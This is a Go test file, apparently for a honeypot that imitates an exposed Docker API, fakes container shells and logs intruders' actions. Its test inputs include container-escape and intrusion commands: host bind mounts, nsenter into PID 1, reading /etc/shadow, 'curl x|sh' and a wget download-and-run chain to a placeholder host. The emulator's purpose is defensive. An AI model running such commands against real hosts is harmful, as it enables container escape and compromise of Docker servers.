	h := &host{id: testIdentity(), hostname: "srv-prod-01", listen: "0.0.0.0:2375"}
	c := &container{path: "sh", config: &config{Hostname: "box", Env: []string{"A=b"}, WorkingDir: "/etc"}, host: &hostConfig{PidMode: "host"}, image: &image{shell: "ash"},
		mounts: []mountPoint{{Type: "bind", Source: "/", Destination: "/data/host"}}}
	for line, want := range map[string]string{
		"uname": "Linux\n", "pwd": "/etc\n", "env": "A=b\nHOSTNAME=box\nHOME=/root\n", "echo a 'b'": "a 'b\n", "cat hostname": "box\n",
		"cat /data/host/etc/shadow": "cat: can't open '/data/host/etc/shadow': Permission denied\n", "cat /etc": "cat: can't open '/etc': Is a directory\n",
		"cat /data/host/etc": "cat: can't open '/data/host/etc': Is a directory\n", "cat /proc/1/cgroup": "0::/\n", "cat /.dockerenv": "", "cat": "",
		"ls /data": "", "ls /data/host/home": "deploy\n", "ls /tmp": "", "true": "", "mkdir /x": "", "sh -c whoami": "root\n", "sh -c 'id": "",
		"chroot /data/host wget http://a.example:80/x": "wget: unable to resolve host address 'a.example'\n", "chroot /tmp hostname": "box\n",
		"nsenter --target 1 --mount hostname": "srv-prod-01\n", "nsenter -t 1 cat /etc/hostname": "srv-prod-01\n",
	} {
		if got, _, _ := c.box(h).run(strings.Fields(line)); got != want {
			t.Errorf("%s: %q, want %q", line, got, want)
		}
	}
	if out, _, _ := c.box(h).run([]string{"ps"}); !strings.Contains(out, "/usr/bin/dockerd -H fd:// -H tcp://0.0.0.0:2375") {
		t.Errorf("%s", out)
	}
	if out, _, _ := c.box(h).run([]string{"ls", "/"}); !strings.Contains(out, "bin\ndata\ndev\n") {
		t.Errorf("a mount is not listed: %s", out)
	}
	if out, _, _ := c.box(h).run([]string{"cat", "/etc/os-release"}); !strings.Contains(out, "Alpine") {
		t.Errorf("%s", out)
	}
	c.host = &hostConfig{}
	if out, _, _ := c.box(h).run([]string{"ps"}); !strings.HasSuffix(out, "0:00 sh\n") {
		t.Errorf("%s", out)
	}
	if out, _, _ := c.box(h).run([]string{"nsenter", "-t", "1", "hostname"}); out != "" {
		t.Errorf("without the host's processes there is nothing to enter: %s", out)
	}
	for kind, want := range map[string]string{"ash": "/bin/sh: x: not found\n", "bash": "bash: x: command not found\n", "dash": "sh: 1: x: not found\n"} {
		if got, code := (box{kind: kind}).missing("x"); got != want || code != 127 {
			t.Errorf("%s: %q %d", kind, got, code)
		}
	}
	for line, want := range map[string]bool{"curl -s x|sh": true, "wget x -O /tmp/a && chmod +x /tmp/a && /tmp/a": false, "while true; do id; done": false, "echo 'a;b|nope' >> /x": true, "tail -f /dev/null": false, "": true} {
		if ends(line) != want {
			t.Errorf("%q ends: %v", line, !want)
		}
	}
	for line, want := range map[string]bool{"sh": true, "/bin/bash -i": true, "bash -c id": false, "chroot /x": true, "nsenter -t 1 -m sh": true, "id": false, "sh x.sh": false} {
		if isShell(strings.Fields(line)) != want {
			t.Errorf("%q is a shell: %v", line, !want)
		}
	}
}

// --- limits -----------------------------------------------------------------------------

func TestWhatASourceKeepsIsBounded(t *testing.T) {
	e, err := New(Config{Identity: testIdentity(), Sink: &memSink{}, Addr: "127.0.0.1:0"})
	if err != nil {
		t.Fatal(err)
	}
	now := time.Now()
	w := e.worlds.of("192.0.2.1", now)
	w.mu.Lock()
	img, _ := w.findImage("alpine")
	planted := len(w.containers)
	for i := range 200 {
		c := &container{id: fmt.Sprintf("%064x", i+1), name: fmt.Sprint("n", i), config: &config{}, host: &hostConfig{}, image: img, bytes: 1000}
		w.add(c)
		w.addExec(&execInstance{id: fmt.Sprint(i), c: c, bytes: 1000})
		w.addVolume(&volume{Name: fmt.Sprint("v", i), bytes: 1000})
		w.addNetwork(&network{Name: fmt.Sprint("n", i), bytes: 1000})
		r, _ := parseRef(fmt.Sprint("i", i))
		w.addImage(&image{ref: r, id: fmt.Sprintf("%064x", i), config: &config{}, bytes: 1000})
		for range 3 {
			c.say(logLine{text: strings.Repeat("x", 60<<10)})
		}
	}
	full := w.containers[0].logs
	gone := &container{id: strings.Repeat("f", 64), config: &config{}, host: &hostConfig{}, running: true}
	w.add(gone)
	for i := range maxContainers {
		w.add(&container{id: fmt.Sprintf("%064x", 1000+i), config: &config{}, host: &hostConfig{}, image: img, bytes: 1000, logs: full})
	}
	if gone.running || !gone.gone {
		t.Error("one that made room still runs")
	}
	for i := range 2 * maxExecs {
		w.addExec(&execInstance{id: fmt.Sprint("e", i), c: w.containers[0]})
	}
	w.weigh()
	if n := len(w.containers); n != planted+maxContainers {
		t.Errorf("%d containers", n)
	}
	if len(w.execs) != maxExecs || len(w.volumes) != plantedVolumes+maxVolumes || len(w.networks) != plantedNetworks+maxNetworks || len(w.images) != 5+maxImages {
		t.Errorf("%d execs, %d volumes, %d networks, %d images", len(w.execs), len(w.volumes), len(w.networks), len(w.images))
	}
	if w.findNetwork("bridge") == nil || w.findVolume("reports-db-data") == nil {
		t.Error("a planted one made room")
	}
	before := w.bytes.Load()
	last := w.containers[0]
	last.logs = nil
	w.weigh()
	middle := w.bytes.Load()
	w.remove(last)
	if after := w.bytes.Load(); middle >= before || after != middle-1000 {
		t.Errorf("weights %d, %d, %d", before, middle, after)
	}
	if n := len(w.containers[0].logs); n != 2 {
		t.Errorf("%d lines of log over the limit", n)
	}
	if got, least := w.bytes.Load(), int64((maxContainers-1)*(1000+2*60<<10)); got < least {
		t.Errorf("weighs %d, at least %d is kept", got, least)
	}
	w.mu.Unlock()

	// Many sources, and heavy ones: the ones longest unseen go.
	for i := range maxSources + 10 {
		now = now.Add(time.Millisecond)
		e.worlds.of(fmt.Sprint("s", i), now)
	}
	if n := len(e.worlds.by); n != maxSources || e.worlds.by["192.0.2.1"] != nil {
		t.Errorf("%d sources", n)
	}
	e.worlds.of("s1000", now).bytes.Store(maxBytes)
	e.worlds.of("s1001", now.Add(time.Second)).bytes.Store(1)
	e.worlds.of("s1001", now.Add(2*time.Second))
	if e.worlds.by["s1000"] != nil || e.worlds.by["s1001"] == nil {
		t.Error("the weight is not bounded")
	}
}

func TestConnectionLimits(t *testing.T) {
	c := start(t, Config{MaxRequests: 2, MaxBodyBytes: 100, MaxInputBytes: 4000})
	conn, err := net.Dial("tcp", c.e.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()
	_, _ = io.WriteString(conn, strings.Repeat("GET /_ping HTTP/1.1\r\nHost: x\r\n\r\n", 3))
	b, _ := io.ReadAll(conn)
	if n := strings.Count(string(b), "200 OK"); n != 2 {
		t.Errorf("%d answers", n)
	}
	if d := c.sink.wait(t, event.KindSessionClose, 1)[0]; d["reason"] != "max_requests" {
		t.Errorf("%v", d)
	}
	if r := c.want(400, "POST", "/containers/create", `{"Image":"alpine","Env":["`+strings.Repeat("x", 200)+`"]}`); !strings.Contains(r.body, "unexpected EOF") {
		t.Errorf("%s", r.body)
	}
	// An upload over the connection's budget.
	r, err := http.NewRequest("PUT", c.base+"/containers/reports-db/archive?path=/x", strings.NewReader(string(tarOf(map[string]string{"big": strings.Repeat("x", 9000)}))))
	if err != nil {
		t.Fatal(err)
	}
	if resp, err := hc.Do(r); err == nil {
		resp.Body.Close()
	}
	if d := c.sink.wait(t, event.KindFileUpload, 1)[0]; d["file"] != "/x/big" || d["error"] == "" {
		t.Errorf("%v", d)
	}
}

func TestTheCloseIsTheLastRecord(t *testing.T) {
	c := start(t, Config{})
	c.create("mm", `{"Image":"alpine","OpenStdin":true,"Tty":true}`)
	c.want(204, "POST", "/containers/mm/start", "")
	conns := []*net.TCPConn{}
	for range 5 {
		a, r, _ := c.stream("/containers/mm/attach?stream=1&stdin=1&stdout=1", "", true)
		typing(t, a, r, "id\r", "# ")
		b, _, _ := c.stream("/containers/reports-db/attach?stream=1&stdout=1", "", false)
		conns = append(conns, a, b)
	}
	w, err := http.Get(c.base + "/events")
	if err != nil {
		t.Fatal(err)
	}
	defer w.Body.Close()
	conns[0].Close()
	begin := time.Now()
	c.stop()
	if d := time.Since(begin); d > 3*time.Second {
		t.Errorf("shutting down took %v with streams open", d)
	}
	last := map[string]event.Kind{}
	for _, e := range c.sink.all() {
		last[e.SessionID] = e.Kind
	}
	for id, k := range last {
		if k != event.KindSessionClose {
			t.Errorf("%s ends with %s", id, k)
		}
	}
}

func TestRefs(t *testing.T) {
	for in, want := range map[string]string{
		"alpine": "alpine:latest", "library/alpine": "alpine:latest", "docker.io/library/alpine:3": "alpine:3", "index.docker.io/a/b": "a/b:latest",
		"localhost/x": "localhost/x:latest", "h:5000/x/y:z": "h:5000/x/y:z", "x@sha256:" + strings.Repeat("a", 64): "x@sha256:" + strings.Repeat("a", 64),
		"": "", "A": "", "a:": "", "a:b c": "", "a//b": "", "a@sha256:1": "", "-/x": "", "a..b": "", strings.Repeat("a", 64): "", strings.Repeat("g", 300): "", "a.b_/c": "",
	} {
		r, err := parseRef(in)
		if err != nil && want == "" {
			continue
		}
		if err != nil || r.String() != want {
			t.Errorf("%q: %q, %v; want %q", in, r.String(), err, want)
		}
	}
}

// --- safety -----------------------------------------------------------------------------

// Nothing in the package may reach out, run a program, or touch a file but
// its identity's.
func TestThePackageCannotDialOrRun(t *testing.T) {
	banned := map[string][]string{
		"http": {"Get", "Head", "Post", "PostForm", "Client", "DefaultClient", "Transport", "DefaultTransport", "NewRequest", "NewRequestWithContext", "FileServer", "Dir", "ServeFile"},
		"net":  {"Dial", "DialTimeout", "DialTCP", "DialUDP", "DialIP", "DialUnix", "Dialer", "Listen", "ListenPacket", "LookupHost", "LookupIP", "Resolver"},
		"os":   {"Open", "OpenFile", "Create", "WriteFile", "RemoveAll", "Getenv", "Environ", "Hostname", "StartProcess"},
	}
	imports := []string{"os/exec", "syscall", "unsafe", "plugin", "net/http/httputil", "net/rpc", "net/smtp", "crypto/tls"}
	files, err := filepath.Glob("*.go")
	if err != nil || len(files) < 10 {
		t.Fatal(files, err)
	}
	for _, f := range files {
		if strings.HasSuffix(f, "_test.go") {
			continue
		}
		parsed, err := parser.ParseFile(token.NewFileSet(), f, nil, 0)
		if err != nil {
			t.Fatal(err)
		}
		for _, i := range parsed.Imports {
			if p, _ := strconv.Unquote(i.Path.Value); slices.Contains(imports, p) {
				t.Errorf("%s imports %s", f, p)
			}
		}
		ast.Inspect(parsed, func(n ast.Node) bool {
			if s, ok := n.(*ast.SelectorExpr); ok {
				if x, ok := s.X.(*ast.Ident); ok && (slices.Contains(banned[x.Name], s.Sel.Name) ||
					x.Name == "os" && f != "identity.go" && !strings.HasPrefix(s.Sel.Name, "Mode") && s.Sel.Name != "FileMode") {
					t.Errorf("%s uses %s.%s", f, x.Name, s.Sel.Name)
				}
			}
			return true
		})
	}
}

// answer runs one request without a connection.
func answer(e *Emulator, method, target, contentType, body string) *httptest.ResponseRecorder {
	r := httptest.NewRequest("GET", "/", strings.NewReader(body))
	r.Method = method
	if u, err := r.URL.Parse(target); err == nil {
		r.URL = u
	}
	r.Header.Set("Content-Type", contentType)
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Millisecond)
	defer cancel()
	w := httptest.NewRecorder()
	q := &call{Conn: &netweb.Conn{Source: "192.0.2.1"}, ctx: ctx, e: e, w: w, r: r.WithContext(ctx), now: time.Now(), put: func(event.Kind, map[string]string) {}}
	defer func() {
		if p := recover(); p != nil && p != http.ErrAbortHandler {
			panic(p)
		}
	}()
	q.serve()
	return w
}

// Any request gets an answer, whatever the ones before it left behind.
func FuzzAnswer(f *testing.F) {
	e, err := New(Config{Identity: testIdentity(), Sink: &memSink{}, Addr: "127.0.0.1:0", PullTime: time.Microsecond})
	if err != nil {
		f.Fatal(err)
	}
	const js = "application/json"
	f.Add("POST", "/v1.43/containers/create?name=f", js, escaping)
	f.Add("POST", "/containers/create", js, `{"Image":"alpine","HostConfig":{"Mounts":[{"Type":"volume","Target":"/a"}],"NetworkMode":"container:f"},"NetworkingConfig":{"EndpointsConfig":{"bridge":null}}}`)
	for _, p := range []string{"start", "stop", "restart", "pause", "unpause", "exec", "wait", "attach?stream=1", "rename?name=g", "update"} {
		f.Add("POST", "/containers/f/"+p, js, `{"Cmd":["sh","-c","id"],"Binds":["/:/x"]}`)
	}
	for _, p := range []string{"json", "logs?stdout=1&stderr=1", "top", "stats?stream=0", "archive?path=/etc/passwd", "export", "changes"} {
		f.Add("GET", "/containers/f/"+p, "", "")
	}
	f.Add("GET", `/containers/json?all=1&filters={"label":{"a=b":true}}`, "", "")
	f.Add("DELETE", "/containers/f?force=1", "", "")
	f.Add("POST", "/images/create?fromImage=a/b&tag=c", "", "")
	f.Add("POST", "/images/load", "", string(tarOf(map[string]string{"manifest.json": `[{"RepoTags":["x"]}]`})))
	f.Add("POST", "/build?t=x", "", string(tarOf(map[string]string{"Dockerfile": "FROM alpine\nCMD id"})))
	f.Add("PUT", "/containers/f/archive?path=/x", "", string(tarOf(map[string]string{"a": "b"})))
	f.Add("POST", "/networks/create", js, `{"Name":"n"}`)
	f.Add("POST", "/volumes/create", js, `{"DriverOpts":{"device":"/"}}`)
	f.Add("POST", "/commit?container=f&repo=x", js, "")
	f.Fuzz(func(t *testing.T, method, target, contentType, body string) {
		w := answer(e, method, target, contentType, body)
		if w.Code < 200 || w.Code > 599 {
			t.Fatalf("status %d", w.Code)
		}
		if ct := w.Header().Get("Content-Type"); ct == js && w.Code >= 400 && !json.Valid(w.Body.Bytes()) {
			t.Fatalf("not JSON: %.200s", w.Body)
		}
		for _, p := range []string{"/containers/json?all=1", "/images/json", "/networks", "/volumes", "/info", "/system/df"} {
			if w := answer(e, "GET", p, "", ""); w.Code != 200 || !json.Valid(w.Body.Bytes()) {
				t.Fatalf("%s then: %d %.200s", p, w.Code, w.Body)
			}
		}
	})
}

// No line typed breaks the table of commands, or gets out of it.
func FuzzCommand(f *testing.F) {
	e, err := New(Config{Identity: testIdentity(), Sink: &memSink{}, Addr: "127.0.0.1:0"})
	if err != nil {
		f.Fatal(err)
	}
	w := e.worlds.of("192.0.2.1", time.Now())
	c := &container{id: strings.Repeat("a", 64), config: &config{Hostname: "box"}, host: &hostConfig{PidMode: "host"}, image: w.images[2], mounts: []mountPoint{{Type: "bind", Source: "/", Destination: "/mnt"}}}
	for _, l := range []string{"id", "cat /mnt/../etc/passwd x", "chroot /mnt", "chroot . sh -c", "nsenter -t 1 -m -- sh -c 'id'", "nsenter -t", "ls -la /", "cd ..", "echo 'a' >> b", "sh -c id", "wget x://", "exit 999999999999999999999"} {
		f.Add(l)
	}
	f.Fuzz(func(t *testing.T, line string) {
		words := strings.Fields(line)
		if len(words) == 0 {
			return
		}
		q := &call{e: e}
		client, server := net.Pipe()
		client.Close()
		code, stack := q.typed(&stream{conn: server}, []box{c.box(w.h)}, line)
		if code < 0 || code > 255 || len(stack) > 2 {
			t.Fatalf("%q: code %d, %d shells", line, code, len(stack))
		}
		out, code, _ := c.box(w.h).run(words)
		if code < 0 || code > 255 || len(out) > maxLogBytes+64<<10 {
			t.Fatalf("%q: code %d, %d bytes", line, code, len(out))
		}
		isShell(words)
		ends(line)
	})
}

func TestWhatIsGivenAwayIsRecorded(t *testing.T) {
	c := start(t, Config{})
	for path, want := range map[string]string{
		"/containers/reports-db/json":      "docker/reports-db",
		"/containers/billing-reports/json": "docker/reports-db,docker/reports-smtp-key",
		"/containers/ci-runner/json":       "docker/ci-runner-token",
		"/containers/json":                 "",
	} {
		n := len(c.sink.kind(event.KindSessionInput))
		c.want(200, "GET", path, "")
		if got, there := c.sink.wait(t, event.KindSessionInput, n+1)[n]["gave"]; got != want || there != (want != "") {
			t.Errorf("%s gave %q, want %q", path, got, want)
		}
	}
}
